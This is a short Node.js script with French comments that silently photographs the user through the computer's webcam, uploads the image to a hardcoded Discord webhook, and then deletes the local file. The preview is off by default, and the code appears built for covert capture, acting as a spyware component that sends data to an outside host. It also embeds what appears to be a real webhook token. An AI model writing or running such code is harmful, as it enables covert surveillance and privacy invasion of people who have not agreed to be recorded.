const NodeWebcam = require('node-webcam');
const axios = require('axios');
const FormData = require('form-data');
const fs = require('fs');
const path = require('path');

// ───── CONFIG ─────
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1578522851277803614/x26yiGpxYgDvNO1GcgniXZAuXbGyO2xiNDL0W2s4_fZghYUyJmf2Us9xw9oGSaimi7No';
const IMAGE_PATH = path.join(__dirname, 'snap.jpg');
const SHOW_PREVIEW = false;      // mets true pour voir la capture
const CAPTURE_DELAY = 500;       // ms avant de déclencher (laisser la caméra s'initialiser)
// ─────────────────

const webcam = NodeWebcam.create({
  width: 1280,
  height: 720,
  quality: 90,
  output: 'jpg',
  device: false,
  callbackReturn: 'location',
  verbose: false
});

async function takeSnap() {
  return new Promise((resolve, reject) => {
    webcam.capture(IMAGE_PATH, (err, data) => {
      if (err) return reject(err);
      resolve(data);
    });
  });
}

async function sendToWebhook(filePath, content = '📸 Webcam snapshot') {
  const form = new FormData();
  form.append('content', content);
  form.append('file', fs.createReadStream(filePath), {
    filename: path.basename(filePath),
    contentType: 'image/jpeg'
  });

  return axios.post(WEBHOOK_URL, form, {
    headers: form.getHeaders(),
    maxBodyLength: Infinity,
    timeout: 20000
  });
}

(async () => {
  try {
    console.log('[+] Ouverture caméra...');
    await new Promise(r => setTimeout(r, CAPTURE_DELAY));
    
    console.log('[+] Capture...');
    await takeSnap();
    
    if (!fs.existsSync(IMAGE_PATH)) {
      throw new Error('Fichier non créé');
    }
    const size = fs.statSync(IMAGE_PATH).size;
    if (size < 1024) {
      throw new Error(`Fichier trop petit (${size} octets) — webcam inaccessible ?`);
    }
    console.log(`[+] Image capturée : ${size} octets`);

    if (SHOW_PREVIEW) {
      const { exec } = require('child_process');
      exec(`start "" "${IMAGE_PATH}"`);
    }

    console.log('[+] Envoi au webhook...');
    const res = await sendToWebhook(IMAGE_PATH);
    console.log(`[+] Envoyé. Status HTTP : ${res.status}`);

    // Nettoyage (supprime la photo locale après envoi)
    fs.unlinkSync(IMAGE_PATH);
    console.log('[+] Fichier local supprimé.');
  } catch (e) {
    console.error('[-] Erreur :', e.message);
    process.exitCode = 1;
  }
})();